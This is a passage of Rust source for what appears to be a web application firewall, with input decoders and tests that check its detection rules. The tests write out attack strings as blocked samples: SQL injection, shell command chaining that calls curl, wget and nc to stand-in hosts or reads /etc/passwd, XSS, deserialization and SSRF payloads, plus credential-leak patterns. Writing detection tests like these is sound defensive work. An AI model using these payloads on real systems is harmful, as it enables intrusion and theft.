            let reference = &after_ampersand[..end];
            if let Some(character) = xml_character_reference(reference) {
                output.push(character);
                position += end + 2;
                continue;
            }
        }
        let character = rest.chars().next().expect("XML attribute remains");
        output.push(character);
        position += character.len_utf8();
    }
    output
}

fn xml_tag_parts(tag: &str) -> Option<(&str, &str)> {
    let tag = tag.strip_prefix('<')?.strip_suffix('>')?.trim();
    let end = tag.find(char::is_whitespace).unwrap_or(tag.len());
    Some((tag[..end].trim_end_matches('/'), tag[end..].trim()))
}

fn xml_tag_attributes(mut attributes: &str) -> impl Iterator<Item = (&str, &str)> {
    std::iter::from_fn(move || {
        loop {
            attributes = attributes.trim_start();
            if attributes.is_empty() || attributes.starts_with('/') {
                return None;
            }
            let name_end = attributes
                .find(|character: char| character.is_whitespace() || matches!(character, '=' | '/'))
                .unwrap_or(attributes.len());
            if name_end == 0 {
                attributes = &attributes[1..];
                continue;
            }
            let name = &attributes[..name_end];
            attributes = attributes[name_end..].trim_start();
            let Some(rest) = attributes.strip_prefix('=') else {
                continue;
            };
            attributes = rest.trim_start();
            let Some(quote) = attributes
                .chars()
                .next()
                .filter(|quote| matches!(quote, '\'' | '"'))
            else {
                continue;
            };
            attributes = &attributes[quote.len_utf8()..];
            let Some(value_end) = attributes.find(quote) else {
                attributes = "";
                return None;
            };
            let value = &attributes[..value_end];
            attributes = &attributes[value_end + quote.len_utf8()..];
            return Some((name, value));
        }
    })
}

fn find_xml_terminator(source: &[u8], marker: &[u8]) -> Option<usize> {
    memchr::memmem::find(source, marker).map(|at| at + marker.len())
}

fn xml_reference_end(source: &[u8], start: usize) -> Option<usize> {
    let end = source[start + 1..]
        .iter()
        .position(|byte| *byte == b';')?
        .checked_add(start + 1)?;
    if end.saturating_sub(start) > 66 {
        return None;
    }
    let value = std::str::from_utf8(&source[start + 1..end]).ok()?;
    xml_character_reference(value)?;
    Some(end + 1)
}

fn inspectable_xml<'a>(body: &'a [u8]) -> std::borrow::Cow<'a, str> {
    let source = xml_source(body).unwrap_or_else(|| String::from_utf8_lossy(body));
    if !source.contains('&') {
        return source;
    }
    let mut output = String::with_capacity(source.len());
    let mut position = 0;
    while position < source.len() {
        let rest = &source[position..];
        let terminator = if rest.starts_with("<!--") {
            Some(("-->", 4))
        } else if rest.starts_with("<![CDATA[") {
            Some(("]]>", 9))
        } else if rest.starts_with("<?") {
            Some(("?>", 2))
        } else {
            None
        };
        if let Some((terminator, prefix)) = terminator {
            let length = rest
                .find(terminator)
                .map_or(rest.len(), |end| end + terminator.len());
            let length = length.max(prefix.min(rest.len()));
            output.push_str(&rest[..length]);
            position += length;
            continue;
        }
        if rest.starts_with('&') {
            if let Some(end) = rest[1..].find(';') {
                let value = &rest[1..end + 1];
                let length = end + 2;
                if let Some(character) = xml_character_reference(value) {
                    output.push(character);
                } else {
                    output.push_str(&rest[..length]);
                }
                position += length;
                continue;
            }
        }
        let character = rest.chars().next().expect("nonempty XML text");
        output.push(character);
        position += character.len_utf8();
    }
    output.into()
}

fn xml_source(body: &[u8]) -> Option<std::borrow::Cow<'_, str>> {
    if body.starts_with(&[0x00, 0x00, 0xFE, 0xFF])
        || body.starts_with(&[0xFF, 0xFE, 0x00, 0x00])
        || body.starts_with(&[0x00, 0x00, 0x00, b'<'])
        || body.starts_with(&[b'<', 0x00, 0x00, 0x00])
    {
        return None;
    }
    let utf16 = if body.starts_with(&[0xFE, 0xFF]) {
        Some((2, true))
    } else if body.starts_with(&[0xFF, 0xFE]) {
        Some((2, false))
    } else if body.len() >= 4 && body[0] == 0 && body[2] == 0 {
        Some((0, true))
    } else if body.len() >= 4 && body[1] == 0 && body[3] == 0 {
        Some((0, false))
    } else {
        None
    };
    if let Some((offset, big_endian)) = utf16 {
        let bytes = body.get(offset..)?;
        if bytes.len() % 2 != 0 {
            return None;
        }
        let units = bytes
            .chunks_exact(2)
            .map(|pair| {
                let pair = [pair[0], pair[1]];
                if big_endian {
                    u16::from_be_bytes(pair)
                } else {
                    u16::from_le_bytes(pair)
                }
            })
            .collect::<Vec<_>>();
        return String::from_utf16(&units).ok().map(Into::into);
    }
    std::str::from_utf8(body).ok().map(Into::into)
}

fn xml_character_reference(value: &str) -> Option<char> {
    let codepoint = match value {
        "amp" => return Some('&'),
        "apos" => return Some('\''),
        "gt" => return Some('>'),
        "lt" => return Some('<'),
        "quot" => return Some('"'),
        value if value.starts_with("#x") || value.starts_with("#X") => {
            u32::from_str_radix(&value[2..], 16).ok()?
        }
        value if value.starts_with('#') => value[1..].parse::<u32>().ok()?,
        _ => return None,
    };
    let valid = matches!(codepoint, 0x9 | 0xA | 0xD)
        || matches!(codepoint, 0x20..=0xD7FF | 0xE000..=0xFFFD | 0x10000..=0x10FFFF);
    valid.then(|| char::from_u32(codepoint)).flatten()
}

pub fn decode(input: &str) -> String {
    let once = decode_percent_layer(input);
    decode_percent_layer(&once)
}

fn decode_percent_layer(input: &str) -> String {
    percent_decode(input.replace('+', " ").as_bytes())
        .decode_utf8_lossy()
        .into_owned()
}

fn decode_request_url_layers(input: &str) -> String {
    decode_percent_layer(&decode(input))
}

fn push_decoded_request_input(inputs: &mut Vec<(Target, String)>, target: Target, input: &str) {
    let decoded = decode(input);
    let deeper = decode_percent_layer(&decoded);
    inputs.push((target, decoded.clone()));
    if deeper != decoded {
        inputs.push((target, deeper));
    }
}

fn base64_targets(input: &str, align_partial_prefix: bool) -> Vec<String> {
    let mut targets = Vec::new();
    visit_base64_targets(input, align_partial_prefix, |decoded| {
        targets.push(decoded.to_owned());
        true
    });
    targets
}

fn visit_base64_targets(
    input: &str,
    align_partial_prefix: bool,
    mut visit: impl FnMut(&str) -> bool,
) {
    const MIN_TOKEN_BYTES: usize = 16;
    const TOKEN_WINDOW_BYTES: usize = 64 * 1024;
    const TOKEN_OVERLAP_BYTES: usize = MAX_RULE_PATTERN_BYTES.div_ceil(3) * 4;

    let bytes = input.as_bytes();
    let mut cursor = 0;
    while cursor < bytes.len() {
        while cursor < bytes.len() && !is_base64_byte(bytes[cursor]) {
            cursor += 1;
        }
        let token_start = cursor;
        let mut token = Vec::new();
        while cursor < bytes.len() {
            if is_base64_byte(bytes[cursor]) {
                token.push(bytes[cursor]);
                cursor += 1;
                continue;
            }
            if matches!(bytes[cursor], b'\r' | b'\n') {
                let line_break = cursor;
                while cursor < bytes.len() && matches!(bytes[cursor], b'\r' | b'\n') {
                    cursor += 1;
                }
                if !token.is_empty() && cursor < bytes.len() && is_base64_byte(bytes[cursor]) {
                    continue;
                }
                cursor = line_break;
            }
            break;
        }
        if token.len() < MIN_TOKEN_BYTES {
            continue;
        }
        let Ok(token) = std::str::from_utf8(&token) else {
            continue;
        };
        let phase_count = if align_partial_prefix && token_start == 0 {
            4
        } else {
            1
        };
        for phase in 0..phase_count {
            let Some(token) = token.get(phase..) else {
                continue;
            };
            if token.len() < MIN_TOKEN_BYTES {
                continue;
            }
            if token.len() <= TOKEN_WINDOW_BYTES {
                if let Some(decoded) = decode_base64(token) {
                    if !visit(&decoded) {
                        return;
                    }
                }
                continue;
            }
            let mut window_start = 0;
            while window_start < token.len() {
                let end = (window_start + TOKEN_WINDOW_BYTES).min(token.len());
                if let Some(decoded) = decode_base64(&token[window_start..end]) {
                    if !visit(&decoded) {
                        return;
                    }
                }
                if end == token.len() {
                    break;
                }
                window_start = end - TOKEN_OVERLAP_BYTES;
            }
        }
    }
}

fn decode_base64(input: &str) -> Option<String> {
    STANDARD
        .decode(input)
        .or_else(|_| STANDARD_NO_PAD.decode(input))
        .or_else(|_| URL_SAFE.decode(input))
        .or_else(|_| URL_SAFE_NO_PAD.decode(input))
        .ok()
        .map(|decoded| String::from_utf8_lossy(&decoded).into_owned())
}

fn is_base64_byte(byte: u8) -> bool {
    byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'-' | b'_' | b'=')
}

fn xss_entity_targets(input: &str) -> Vec<String> {
    let mut targets = Vec::new();
    if let Some(decoded) = decode_xss_html_entities(input) {
        targets.push(decoded);
    }
    let mut candidates = targets.clone();
    candidates.push(input.to_owned());
    for target in candidates {
        let compact = target
            .chars()
            .filter(|character| !matches!(character, '\t' | '\r' | '\n'))
            .collect::<String>();
        if compact != target && !targets.contains(&compact) {
            targets.push(compact);
        }
    }
    targets
}

fn decode_xss_html_entities(input: &str) -> Option<String> {
    static NAMED: LazyLock<HashMap<&'static [u8], &'static str>> = LazyLock::new(|| {
        html_escape::NAMED_ENTITIES
            .iter()
            .copied()
            .collect::<HashMap<_, _>>()
    });
    static MAX_NAME_BYTES: LazyLock<usize> = LazyLock::new(|| {
        NAMED
            .keys()
            .map(|name| name.len())
            .max()
            .unwrap_or_default()
    });

    let bytes = input.as_bytes();
    let mut output = String::with_capacity(input.len());
    let mut copied = 0;
    let mut cursor = 0;
    let mut changed = false;
    while let Some(relative) = bytes[cursor..].iter().position(|byte| *byte == b'&') {
        let start = cursor + relative;
        let (end, value) = if let Some((end, character)) = xss_numeric_entity(bytes, start) {
            (end, character.to_string())
        } else {
            let mut name_end = start + 1;
            while name_end < bytes.len()
                && name_end - (start + 1) < *MAX_NAME_BYTES
                && bytes[name_end].is_ascii_alphanumeric()
            {
                name_end += 1;
            }
            let entity = (start + 2..=name_end)
                .rev()
                .find_map(|end| NAMED.get(&bytes[start + 1..end]).map(|value| (end, *value)));
            let Some((mut end, value)) = entity else {
                cursor = start + 1;
                continue;
            };
            if bytes.get(end) == Some(&b';') {
                end += 1;
            } else if bytes
                .get(end)
                .is_some_and(|byte| byte.is_ascii_alphanumeric() || *byte == b'=')
            {
                cursor = start + 1;
                continue;
            }
            (end, value.to_owned())
        };
        output.push_str(&input[copied..start]);
        output.push_str(&value);
        cursor = end;
        copied = end;
        changed = true;
    }
    if changed {
        output.push_str(&input[copied..]);
        Some(output)
    } else {
        None
    }
}

fn xss_numeric_entity(bytes: &[u8], start: usize) -> Option<(usize, char)> {
    if bytes.get(start..start + 2) != Some(b"&#") {
        return None;
    }
    let mut digits = start + 2;
    let radix = if matches!(bytes.get(digits), Some(b'x' | b'X')) {
        digits += 1;
        16
    } else {
        10
    };
    let digit_start = digits;
    while bytes.get(digits).is_some_and(|byte| match radix {
        16 => byte.is_ascii_hexdigit(),
        _ => byte.is_ascii_digit(),
    }) {
        digits += 1;
    }
    if digits == digit_start {
        return None;
    }
    let value = u32::from_str_radix(
        std::str::from_utf8(&bytes[digit_start..digits]).ok()?,
        radix,
    )
    .ok()?;
    let character = char::from_u32(value)?;
    let end = if bytes.get(digits) == Some(&b';') {
        digits + 1
    } else {
        digits
    };
    Some((end, character))
}

fn ssrf_url_targets(input: &str) -> Vec<String> {
    const MAX_URL_BYTES: usize = 4096;
    const MAX_URLS: usize = 256;
    const PRIVATE_TARGET: &str = "http://10.0.0.1/";
    const URL_PREFIXES: [&[u8]; 13] = [
        b"http://",
        b"https://",
        b"ws://",
        b"wss://",
        b"ftp://",
        b"sftp://",
        b"tftp://",
        b"gopher://",
        b"dict://",
        b"ldap://",
        b"ldaps://",
        b"smb://",
        b"//",
    ];

    let bytes = input.as_bytes();
    let mut targets = Vec::new();
    let mut offset = 0;
    let mut urls = 0;

    while offset < bytes.len() {
        let Some((start, prefix)) = (offset..bytes.len()).find_map(|index| {
            URL_PREFIXES.iter().find_map(|prefix| {
                bytes
                    .get(index..index.saturating_add(prefix.len()))
                    .is_some_and(|value| value.eq_ignore_ascii_case(prefix))
                    .then_some((index, *prefix))
            })
        }) else {
            break;
        };
        let authority_start = start + prefix.len();
        let authority_end = input[authority_start..]
            .char_indices()
            .find(|(_, ch)| ch.is_ascii_whitespace() || matches!(ch, '/' | '?' | '#' | '\\'))
            .map_or(input.len(), |(relative, _)| authority_start + relative);
        let host_start = input[authority_start..authority_end]
            .rfind('@')
            .map_or(authority_start, |relative| authority_start + relative + 1);
        let mut in_authority = true;
        let mut in_brackets = false;
        let end = input[start..]
            .char_indices()
            .find(|(relative, ch)| {
                let absolute = start + *relative;
                if absolute < authority_start {
                    return false;
                }
                if in_authority {
                    if *ch == '[' && !in_brackets {
                        if absolute < host_start {
                            return false;
                        }
                        if absolute == host_start {
                            in_brackets = true;
                            return false;
                        }
                    }
                    if in_brackets {
                        if *ch == ']' {
                            in_brackets = false;
                            return false;
                        }
                        if matches!(*ch, '/' | '?' | '#' | '\\') || ch.is_ascii_whitespace() {
                            in_brackets = false;
                            in_authority = false;
                        } else {
                            return false;
                        }
                    }
                    if *ch == ']' {
                        if absolute < host_start {
                            return false;
                        }
                    }
                    if matches!(*ch, '/' | '?' | '#' | '\\') {
                        in_authority = false;
                    }
                }
                ch.is_ascii_whitespace()
                    || matches!(
                        ch,
                        '"' | '\''
                            | '<'
                            | '>'
                            | '`'
                            | '('
                            | ')'
                            | '['
                            | ']'
                            | '{'
                            | '}'
                            | ','
                            | ';'
                            | '\\'
                    )
            })
            .map_or(input.len(), |(relative, _)| start + relative);
        let candidate = &input[start..end];
        urls += 1;
        if urls > MAX_URLS || candidate.len() > MAX_URL_BYTES {
            targets.push(PRIVATE_TARGET.to_owned());
            break;
        }
        let parsed = if candidate.starts_with("//") {
            url::Url::parse(&format!("http:{candidate}"))
        } else {
            url::Url::parse(candidate)
        };
        if let Ok(mut url) = parsed
            && url.host().is_some()
        {
            let web_scheme = matches!(url.scheme(), "http" | "https");
            let host = url.host().map(|host| host.to_string());
            let _ = url.set_username("");
            let _ = url.set_password(None);
            if web_scheme {
                url.set_path("/");
                url.set_query(None);
                url.set_fragment(None);
                targets.push(url.to_string());
            } else if let Some(host) = host {
                targets.push(format!("http://{host}/"));
            }
        }
        offset = end.max(start + prefix.len());
    }

    targets
}

fn json_text(raw: &str) -> Result<String, serde_json::Error> {
    let events = json_events(raw)?;
    let mut text = String::new();
    let mut after_key = false;
    for event in events {
        match event {
            JsonEvent::Key(key) => {
                if !text.is_empty() && !after_key {
                    text.push('\u{1f}');
                }
                text.push_str(&key);
                text.push(':');
                after_key = true;
            }
            JsonEvent::Value(value) => {
                if !text.is_empty() && !after_key {
                    text.push('\u{1f}');
                }
                text.push_str(&value);
                after_key = false;
            }
            JsonEvent::Reset => after_key = false,
        }
    }
    Ok(text)
}

fn json_text_documents(body: &[u8]) -> Result<String, serde_json::Error> {
    let mut documents =
        serde_json::Deserializer::from_slice(body).into_iter::<Box<serde_json::value::RawValue>>();
    let mut text = String::new();
    while let Some(document) = documents.next() {
        let parsed = json_text(document?.get())?;
        if !parsed.is_empty() {
            if !text.is_empty() {
                text.push('\u{1f}');
            }
            text.push_str(&parsed);
        }
    }
    Ok(text)
}

fn json_events(raw: &str) -> Result<Vec<JsonEvent>, serde_json::Error> {
    let value = raw.trim_start();
    match value.as_bytes().first() {
        Some(b'"') => {
            serde_json::from_str::<String>(value).map(|value| vec![JsonEvent::Value(value)])
        }
        Some(b'{') => serde_json::from_str::<JsonObject>(value).map(|value| value.0),
        Some(b'[') => serde_json::from_str::<JsonArray>(value).map(|value| value.0),
        Some(b'-' | b'0'..=b'9') => Ok(vec![JsonEvent::Value(value.to_owned())]),
        _ => Ok(vec![JsonEvent::Reset]),
    }
}

enum JsonEvent {
    Key(String),
    Value(String),
    Reset,
}

struct JsonObject(Vec<JsonEvent>);

impl<'de> Deserialize<'de> for JsonObject {
    fn deserialize<D: de::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        deserializer.deserialize_map(JsonObjectVisitor)
    }
}

struct JsonArray(Vec<JsonEvent>);

impl<'de> Deserialize<'de> for JsonArray {
    fn deserialize<D: de::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        deserializer.deserialize_seq(JsonArrayVisitor)
    }
}

struct JsonObjectVisitor;

impl<'de> de::Visitor<'de> for JsonObjectVisitor {
    type Value = JsonObject;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a JSON value")
    }

    fn visit_map<A: de::MapAccess<'de>>(self, mut map: A) -> Result<Self::Value, A::Error> {
        let mut events = vec![JsonEvent::Reset];
        while let Some(key) = map.next_key::<String>()? {
            let value = map.next_value::<Box<serde_json::value::RawValue>>()?;
            events.push(JsonEvent::Key(key));
            events.extend(json_events(value.get()).map_err(de::Error::custom)?);
        }
        events.push(JsonEvent::Reset);
        Ok(JsonObject(events))
    }
}

struct JsonArrayVisitor;

impl<'de> de::Visitor<'de> for JsonArrayVisitor {
    type Value = JsonArray;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a JSON array")
    }

    fn visit_seq<A: de::SeqAccess<'de>>(self, mut seq: A) -> Result<Self::Value, A::Error> {
        let mut events = vec![JsonEvent::Reset];
        while let Some(value) = seq.next_element::<Box<serde_json::value::RawValue>>()? {
            events.extend(json_events(value.get()).map_err(de::Error::custom)?);
        }
        events.push(JsonEvent::Reset);
        Ok(JsonArray(events))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn default_rule_set() -> RuleSet {
        let files = vec![
            (
                PathBuf::from("request.yaml"),
                include_bytes!("../rules/request.yaml").to_vec(),
            ),
            (
                PathBuf::from("response.yaml"),
                include_bytes!("../rules/response.yaml").to_vec(),
            ),
        ];
        let mut rules = RuleSet::default();
        rules.extend(&files, &mut HashMap::new(), false).unwrap();
        rules
    }

    #[test]
    fn default_rule_corpus_allows_normal_web_flows_and_blocks_attacks() {
        let rules = default_rule_set();
        let categories = HashMap::new();
        let headers = HeaderMap::new();
        let benign_requests = [
            ("GET", "/", "", "", ""),
            (
                "GET",
                "/search",
                "q=choose+your+plan&sort=updated_at",
                "",
                "",
            ),
            (
                "POST",
                "/api/orders",
                "",
                r#"{"product":"pro","note":"Please select a delivery window","quantity":2}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"I compared union plans and chose the annual option."}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"The extractvalue and updatexml functions process XML data."}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"Command documentation lists bash, -c, and powershell flags."}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"Pickle GLOBAL opcodes can refer to Python modules and functions."}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"LDAP filter examples use (uid=*), and HTTP/1.1 is a protocol version."}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"Node.js JSON serialization handles ordinary nested objects."}"#,
                "application/json",
            ),
            (
                "POST",
                "/api/comments",
                "",
                r#"{"text":"The template displays {{customerName}}; the arithmetic result is 7 * 7."}"#,
                "application/json",
            ),
            ("GET", "/search", "q=foo%20%27bar%27", "", ""),
            ("GET", "/assets/app.js", "v=2026.11.30", "", ""),
        ];
        for (method, path, query, body, media) in benign_requests {
            let method = Method::from_bytes(method.as_bytes()).unwrap();
            let scope = Scope::new(&categories, &[], &method, path);
            let uri = format!("{path}?{query}").parse().unwrap();
            let matched = rules.request_sample(&uri, &headers, body.as_bytes(), media, &scope);
            assert!(
                matched.is_none(),
                "benign {method} {uri} matched {:?}",
                matched.map(|rule| &rule.name)
            );
        }

        let attacks = [
            (
                "/search",
                Some("q=1%20%3D%201%20OR%201"),
                "",
                "",
                "sqli-union-select",
            ),
            (
                "/search",
                Some("q=1%27%20UNION%20SELECT%20password%20FROM%20users"),
                "",
                "",
                "sqli-union-select",
            ),
            (
                "/api/search",
                None,
                r#"{"filter":"extractvalue(1,concat(0x7e,version()))"}"#,
                "application/json",
                "sqli-error-based-xml",
            ),
            (
                "/api/tools",
                None,
                r#"{"cmd":"powershell -EncodedCommand YwBhAGwAYwA="}"#,
                "application/json",
                "cmdi-shell-interpreter",
            ),
            (
                "/api/import",
                None,
                r#"{"payload":"cos\nsystem\n(S'id'\ntR."}"#,
                "application/json",
                "deserialization-python-pickle",
            ),
            (
                "/api/directory/search",
                None,
                r#"{"filter":"*)(|(uid=*))"}"#,
                "application/json",
                "ldap-filter-injection",
            ),
            (
                "/api/proxy",
                None,
                r#"{"payload":"GET /admin HTTP/1.1\r\nHost: internal\r\n\r\n"}"#,
                "application/json",
                "http-request-smuggling",
            ),
            (
                "/api/import",
                None,
                r#"{"payload":"_$$ND_FUNC$$_"}"#,
                "application/json",
                "deserialization-nodejs-function",
            ),
            (
                "/api/import",
                None,
                r#"{"payload":"XyQkTkRfRlVOQyQkXw=="}"#,
                "application/json",
                "deserialization-nodejs-function",
            ),
            (
                "/api/render",
                None,
                r#"{"template":"{{7*7}}"}"#,
                "application/json",
                "template-injection-expression",
            ),
            (
                "/api/comments",
                None,
                r#"{"text":"<img src=x onerror=alert(1)>"}"#,
                "application/json",
                "xss-event-handler",
            ),
            (
                "/api/import",
                None,
                r#"{"url":"http://127.0.0.1/admin"}"#,
                "application/json",
                "ssrf-local-target",
            ),
        ];
        for (path, query, body, media, expected) in attacks {
            let method = if body.is_empty() {
                Method::GET
            } else {
                Method::POST
            };
            let scope = Scope::new(&categories, &[], &method, path);
            let uri = match query {
                Some(query) => format!("{path}?{query}").parse().unwrap(),
                None => path.parse().unwrap(),
            };
            let matched = rules.request_sample(&uri, &headers, body.as_bytes(), media, &scope);
            assert_eq!(matched.map(|rule| rule.name.as_str()), Some(expected));
        }

        let response_scope = Scope::new(&categories, &[], &Method::GET, "/api/orders");
        assert_eq!(
            rules
                .response_body(
                    500,
                    b"SQLSTATE[42000]: syntax error at or near SELECT",
                    &response_scope
                )
                .map(|rule| rule.name.as_str()),
            Some("leak-sql-error")
        );
        assert_eq!(
            rules
                .response_body(
                    200,
                    b"AWS_SECRET_ACCESS_KEY=example-secret-value",
                    &response_scope
                )
                .map(|rule| rule.name.as_str()),
            Some("leak-dotenv")
        );
        assert!(
            rules
                .response_body(
                    500,
                    b"Request failed. Please try again later.",
                    &response_scope
                )
                .is_none()
        );
    }

    #[test]
    fn default_response_rules_have_a_bounded_width_and_still_find_leaks() {
        let rules = default_rule_set();
        // Streaming responses are only inspectable in block mode with a known width.
        let width = rules.max_response_body_match_bytes().expect("bounded");
        assert!(width <= 8 * 1024, "{width}");
        let categories = HashMap::new();
        let scope = Scope::decoded(&categories, &[], "GET", "/");
        let long = "a".repeat(300);
        let samples = [
            "You have an error in your SQL syntax near 'x'".to_owned(),
            "Traceback (most recent call last):".to_owned(),
            "at com.example.shop.Cart.add(Cart.java:42)".to_owned(),
            format!("at Object.<anonymous> (/srv/{long}/app.js:10:15)"),
            "goroutine 17 [running]:".to_owned(),
            "System.NullReferenceException: object".to_owned(),
            "app/models/user.rb:12:in `save'".to_owned(),
            format!("-----BEGIN RSA PRIVATE KEY-----\\n\\n  MIIE{long}"),
            format!("-----BEGIN OPENSSH PRIVATE KEY-----\n{long}"),
            "APP_DB_PASSWORD = supersecretvalue".to_owned(),
            "AWS_SESSION_TOKEN: FwoGZXIvYXdzEXAMPLE".to_owned(),
            "AKIAIOSFODNN7EXAMPLE".to_owned(),
            format!("ghp_{long}"),
            format!("glpat-{long}"),
            format!("xoxb-{long}"),
            format!("sk_live_{long}"),
        ];
        for sample in &samples {
            assert!(
                rules
                    .response_body_media(200, sample.as_bytes(), "text/plain", &scope)
                    .is_some(),
                "{sample}"
            );
        }
        for benign in [
            "data: {\"status\":\"look at the docs\"}",
            "The DB_PASSWORD setting is required.",
            "sk_live_short",
        ] {
            assert!(
                rules
                    .response_body_media(200, benign.as_bytes(), "text/plain", &scope)
                    .is_none(),
                "{benign}"
            );
        }
    }

    #[test]
    fn narrowed_default_rules_keep_attack_variants_and_allow_ordinary_text() {
        let rules = default_rule_set();
        let categories = HashMap::new();
        let headers = HeaderMap::new();
        let encode = |value: &str| {
            value
                .bytes()
                .map(|byte| format!("%{byte:02X}"))
                .collect::<String>()
        };
        let blocked = |uri: &str, body: &str| {
            let method = if body.is_empty() {
                Method::GET
            } else {
                Method::POST
            };
            let uri: Uri = uri.parse().unwrap();
            let scope = Scope::new(&categories, &[], &method, uri.path());
            rules
                .request_sample(&uri, &headers, body.as_bytes(), "application/json", &scope)
                .map(|rule| rule.name.as_str())
        };
        let attacks = [
            // time based SQL injection
            "1 AND SLEEP(5)",
            "1' AND sleep (5)-- -",
            "1 OR SLEEP(0.5)",
            "1 and sleep (if(1=1,5,0))",
            "(SELECT pg_sleep(5))",
            "1 AND BENCHMARK(1000000,MD5(1))",
            "1;WAITFOR DELAY '0:0:5'",
            // stacked queries
            "1; DROP TABLE users",
            "x'; drop database app --",
            "1;select * from users",
            "1; SELECT password FROM users",
            "1;select null,null",
            "1; select 1",
            "1;select pg_sleep(5)",
            "1;select @@version",
            "1; SELECT user()--",
            "1; delete from users",
            "1; update users set role='admin'",
            "1; insert into users values(1)",
            "1; truncate table logs",
            "1; alter table users add x int",
            "1; create table x(id int)",
            // command chaining
            ";id",
            "; id",
            "x;ls",
            "; ls -la",
            "|| id",
            "|cat /etc/passwd",
            "| cat flag.txt",
            "; cat flag",
            "; cat<flag",
            "$(whoami)",
            "$(id)",
            "`id`",
            "| bash",
            "|sh",
            "; sh /tmp/x.sh",
            "&& curl http://evil.example/x",
            "; wget evil.example/x",
            "| nc 10.0.0.1 4444",
            "; rm -rf /tmp/x",
            "; ping -c 4 evil.example",
            "; uname -a",
            "; python -c 'import os'",
            "| perl -e 'x'",
            "; php /tmp/x.php",
            "; node /tmp/a.js",
            "; powershell -enc AAAA",
            "; cmd.exe /c dir",
            // script URIs
            "javascript:alert(1)",
            "javascript: alert(1)",
            "JaVaScRiPt :alert(1)",
            "javascript:\nalert(1)",
            "javascript: void(0)",
            "javascript: window.location='x'",
            "javascript: document.cookie",
            "javascript://%0aalert(1)",
            "vbscript:msgbox(1)",
            // comment terminators
            "admin'--",
            "admin' --",
            "admin'#",
            "admin' #",
            "' --",
            "1\" #",
            "admin\"--",
        ];
        let missed: Vec<_> = attacks
            .iter()
            .filter(|attack| blocked(&format!("/page?q={}", encode(attack)), "").is_none())
            .collect();
        assert!(missed.is_empty(), "attacks no longer blocked: {missed:#?}");
        let sensitive_files = [
            "/backup.sql",
            "/backup.zip",
            "/backup2024.zip",
            "/db.sql",
            "/dump.sql",
            "/mysql-dump.sql.gz",
            "/database.tar.gz",
            "/db_backup_2024.7z",
            "/site.tar.gz",
            "/www.zip",
            "/wwwroot.zip",
            "/public_html.rar",
            "/source.tar",
            "/old.zip",
            "/data.db",
            "/config.php.bak",
            "/index.php.old",
            "/.index.php.swp",
        ];
        let missed: Vec<_> = sensitive_files
            .iter()
            .filter(|path| blocked(path, "").is_none())
            .collect();
        assert!(missed.is_empty(), "files no longer blocked: {missed:#?}");

        let mut false_positives = Vec::new();
        for text in [
            "How much should adults sleep (per night)?",
            "Open the menu; select a size and continue.",
            "Archive the mail; delete the draft.",
            "Skills: Java | Python | Node",
            "plan | id | price",
            "JavaScript: The Good Parts",
            "Read \"Chapter 1\" # notes",
        ] {
            let body = serde_json::json!({ "text": text }).to_string();
            if let Some(rule) = blocked("/api/comments", &body) {
                false_positives.push(format!("{text} -> {rule}"));
            }
        }
        for path in [
            "/files/report.zip",
            "/downloads/setup.tar.gz",
            "/export/data.sql",
            "/releases/website-assets.zip",
        ] {
            if let Some(rule) = blocked(path, "") {
                false_positives.push(format!("{path} -> {rule}"));
            }
        }
        assert!(
            false_positives.is_empty(),
            "false positives: {false_positives:#?}"
        );
    }

    #[test]
    fn exclusions_preserve_unrelated_inputs_and_response_scopes() {
        let files = vec![
            (
                PathBuf::from("request.yml"),
                br#"version: 1
kind: request
patterns:
  - {name: fixture, category: test, targets: [query, body], pattern: MARKER}
"#
                .to_vec(),
            ),
            (
                PathBuf::from("response.yml"),
                br#"version: 1
kind: response
patterns:
  - {name: response-fixture, category: test, min_status: 400, pattern: MARKER}
"#
                .to_vec(),
            ),
        ];
        let mut rules = RuleSet::default();
        rules.extend(&files, &mut HashMap::new(), false).unwrap();
        let exclusions: Vec<Exclusion> = serde_yaml::from_str(
            "- {path: '^/form$', methods: [post], targets: [body], rules: [fixture]}",
        )
        .unwrap();
        let categories = HashMap::new();
        let scope = Scope::new(&categories, &exclusions, &Method::POST, "/form");
        assert!(!rules.has_request_body_rules(&scope));
        assert!(
            rules
                .request_head(
                    &"/form?q=MARKER".parse().unwrap(),
                    &HeaderMap::new(),
                    &scope
                )
                .is_some()
        );
        assert!(rules.response_body(500, b"MARKER", &scope).is_some());
        let scope = Scope::new(&categories, &exclusions, &Method::PUT, "/form");
        assert!(
            rules
                .request_body(b"MARKER", "text/plain", &scope)
                .is_some()
        );
        let categories = HashMap::from([("test".into(), false)]);
        let scope = Scope::new(&categories, &[], &Method::GET, "/form");
        assert!(!rules.has_request_body_rules(&scope));
        assert!(!rules.has_response_rules(500, &scope));
    }
}
